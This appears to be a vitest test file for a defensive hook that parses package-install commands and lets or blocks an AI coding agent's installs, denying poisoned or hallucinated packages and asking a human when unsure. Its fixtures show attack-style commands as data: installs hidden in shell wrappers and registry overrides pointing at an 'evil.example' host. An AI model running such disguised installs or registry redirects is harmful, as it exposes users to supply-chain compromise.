import { describe, expect, it } from "vitest";
import { parseInstallCommand, runClaudeHook } from "../src/hook/claude.js";
import { replayFetchJson } from "../src/intel/http.js";
import type { FetchJson } from "../src/types.js";

describe("parseInstallCommand", () => {
  const specs = (cmd: string) => parseInstallCommand(cmd).specs;
  const concerns = (cmd: string) => parseInstallCommand(cmd).concerns;

  it.each([
    ["npm i -D a b@1", ["a", "b@1"]],
    ["pnpm add -E @x/y@2", ["@x/y@2"]],
    ["cd app && npm install left-pad", ["left-pad"]],
    ["npm install", []],
    ["npm ci", []],
    ["npx create-foo@latest my-app", ["create-foo@latest"]],
    ["npx -y cowsay hi", ["cowsay"]],
    ["pnpm dlx degit x/y", ["degit"]],
    ["yarn add react; bun add zod", ["react", "zod"]],
    ["bunx tsx a.ts", ["tsx"]],
    ["git status", []],
    ["npm run build && npm test", []],
    ["npm i --save-dev=false foo", ["foo"]],
    ["npm i -SE foo", ["foo"]],
  ])("%s", (cmd, expected) => {
    expect(specs(cmd)).toEqual(expected);
    expect(concerns(cmd)).toEqual([]);
  });

  it.each([
    ["sudo npm i evil", ["evil"]],
    ["env FOO=1 npm i evil", ["evil"]],
    ["sh -c 'npm i evil'", ["evil"]],
    ['bash -lc "npm install evil"', ["evil"]],
    ["echo $(npm i evil)", ["evil"]],
    ["x=`npm i evil`", ["evil"]],
    ["npm i a & npm i b", ["a", "b"]],
    ["npm i \\\n  evil", ["evil"]],
    ["if true; then npm i evil; fi", ["evil"]],
    ["(cd app && npm i evil)", ["evil"]],
    ["eval npm i evil", ["evil"]],
    ["cmd /c npm i evil", ["evil"]],
    ["powershell -Command npm i evil", ["evil"]],
    ["& npm i evil", ["evil"]],
    ["C:\\nodejs\\npm.cmd install evil", ["evil"]],
    ["npx.cmd evil-cli", ["evil-cli"]],
    ["/usr/local/bin/npm i evil", ["evil"]],
  ])("sees through wrappers and shell syntax: %s", (cmd, expected) => {
    expect(specs(cmd)).toEqual(expected);
  });

  it.each([
    ["npm --prefix ./app install evil", ["evil"]],
    ["npm -g i evil", ["evil"]],
    ["npm -w pkg-a i evil", ["evil"]],
    ["npm i -w pkg-a evil", ["evil"]],
    ["pnpm -w add evil", ["evil"]],
    ["pnpm add -w evil", ["evil"]],
    ["pnpm --filter web add evil", ["evil"]],
    ["npm --loglevel silent i evil", ["evil"]],
    ["npm install-test evil", ["evil"]],
    ["npm it evil", ["evil"]],
    ["yarn global add evil", ["evil"]],
    ["yarn workspace web add evil", ["evil"]],
  ])("skips global flags and handles subcommand forms: %s", (cmd, expected) => {
    expect(specs(cmd)).toEqual(expected);
  });

  it.each([
    ["npm init vite", ["create-vite"]],
    ["npm create vite@latest my-app", ["create-vite@latest"]],
    ["npm init @vue", ["@vue/create"]],
    ["npm init @scope/foo@1", ["@scope/create-foo@1"]],
    ["pnpm create vite", ["create-vite"]],
    ["yarn create next-app", ["create-next-app"]],
    ["bun create vite", ["create-vite"]],
    ["npm init", []],
    ["npm init -y", []],
  ])("maps init/create to the create-* package it runs: %s", (cmd, expected) => {
    expect(specs(cmd)).toEqual(expected);
  });

  it("npm exec reads -p/--package anywhere before --", () => {
    expect(specs("npm exec cowsay -p evil")).toEqual(["evil"]);
    expect(specs("npm exec --package=evil -- cowsay")).toEqual(["evil"]);
    expect(specs("npm exec --yes -- cowsay -p not-a-package")).toEqual(["cowsay"]);
  });

  it.each([
    "npm i --registry https://evil.example foo",
    "npm i --registry=https://evil.example foo",
    "npm i --@acme:registry=https://evil.example foo",
    "npm_config_registry=https://evil.example npm i foo",
    "NPM_CONFIG_REGISTRY=https://evil.example npm i foo",
    "npm i --userconfig ./x.npmrc foo",
    "npm config set registry https://evil.example && npm i foo",
  ])("flags a registry or config override: %s", (cmd) => {
    expect(concerns(cmd).join(" ")).toMatch(/registry|config/);
  });

  it("does not flag the official registry", () => {
    expect(concerns("npm i --registry=https://registry.npmjs.org/ foo")).toEqual([]);
  });

  it("flags an unrecognised flag and checks its value as a possible package", () => {
    const r = parseInstallCommand("npm i --weird-flag maybe-pkg foo");
    expect(r.specs).toEqual(["maybe-pkg", "foo"]);
    expect(r.concerns.join(" ")).toContain("--weird-flag");
  });

  it("flags installs whose packages come from stdin", () => {
    expect(concerns("cat list.txt | xargs npm i").join(" ")).toContain("stdin");
  });

  it("flags an install command it cannot place, but not plain text in echo or git", () => {
    expect(concerns("time -p npm i evil").length + specs("time -p npm i evil").length).toBeGreaterThan(0);
    expect(concerns("echo npm i evil")).toEqual([]);
    expect(concerns('git commit -m "npm install fix"')).toEqual([]);
    expect(concerns("strace -f npm i evil").join(" ")).toContain("npm");
  });
});

describe("runClaudeHook", () => {
  const deps = { fetchJson: replayFetchJson("fixtures"), now: new Date("2026-12-28T12:00:00Z") };
  const input = (command: string, tool = "Bash") =>
    JSON.stringify({ hook_event_name: "PreToolUse", tool_name: tool, tool_input: { command } });
  const decision = (stdout: string) =>
    (JSON.parse(stdout) as { hookSpecificOutput: { hookEventName: string; permissionDecision: string; permissionDecisionReason: string } })
      .hookSpecificOutput;

  it("denies a poisoned version and says why", async () => {
    const r = await runClaudeHook(input("npm i safehop-demo-axioslike"), deps);
    const d = decision(r.stdout);
    expect(d.hookEventName).toBe("PreToolUse");
    expect(d.permissionDecision).toBe("deny");
    expect(d.permissionDecisionReason).toContain("provenance");
    expect(r.exitCode).toBe(0);
  });

  it("denies a hallucinated package name", async () => {
    expect(decision((await runClaudeHook(input("npm i reactt-dom-xyz"), deps)).stdout).permissionDecision).toBe("deny");
  });

  it("stays silent for a clean install so normal permissions still apply", async () => {
    expect((await runClaudeHook(input("npm i safehop-demo-clean"), deps)).stdout).toBe("");
  });

  it("asks the human for sources it cannot verify", async () => {
    expect(decision((await runClaudeHook(input("npm i github:a/b"), deps)).stdout).permissionDecision).toBe("ask");
  });

  it("asks when the registry cannot be reached", async () => {
    const failing: FetchJson = async () => {
      throw new Error("timeout");
    };
    const r = await runClaudeHook(input("npm i left-pad"), { ...deps, fetchJson: failing });
    expect(decision(r.stdout).permissionDecision).toBe("ask");
  });

  it("asks when a requested version does not exist", async () => {
    expect(decision((await runClaudeHook(input("npm i left-pad@99.0.0"), deps)).stdout).permissionDecision).toBe("ask");
  });

  it("guards the PowerShell tool too", async () => {
    const r = await runClaudeHook(input("npm.cmd i safehop-demo-axioslike", "PowerShell"), deps);
    expect(decision(r.stdout).permissionDecision).toBe("deny");
  });

  it("asks when a clean install points at another registry", async () => {
    const d = decision((await runClaudeHook(input("npm i safehop-demo-clean --registry https://evil.example"), deps)).stdout);
    expect(d.permissionDecision).toBe("ask");
    expect(d.permissionDecisionReason).toContain("registry");
  });

  it("still denies when a concern and a block are both present", async () => {
    const r = await runClaudeHook(input("npm i safehop-demo-axioslike --registry https://evil.example"), deps);
    expect(decision(r.stdout).permissionDecision).toBe("deny");
  });

  it("ignores other tools and non-install commands", async () => {
    expect((await runClaudeHook(JSON.stringify({ tool_name: "Read", tool_input: {} }), deps)).stdout).toBe("");
    expect((await runClaudeHook(input("ls -la"), deps)).stdout).toBe("");
  });

  it("asks on input it cannot parse rather than crashing", async () => {
    expect(decision((await runClaudeHook("not json", deps)).stdout).permissionDecision).toBe("ask");
  });
});
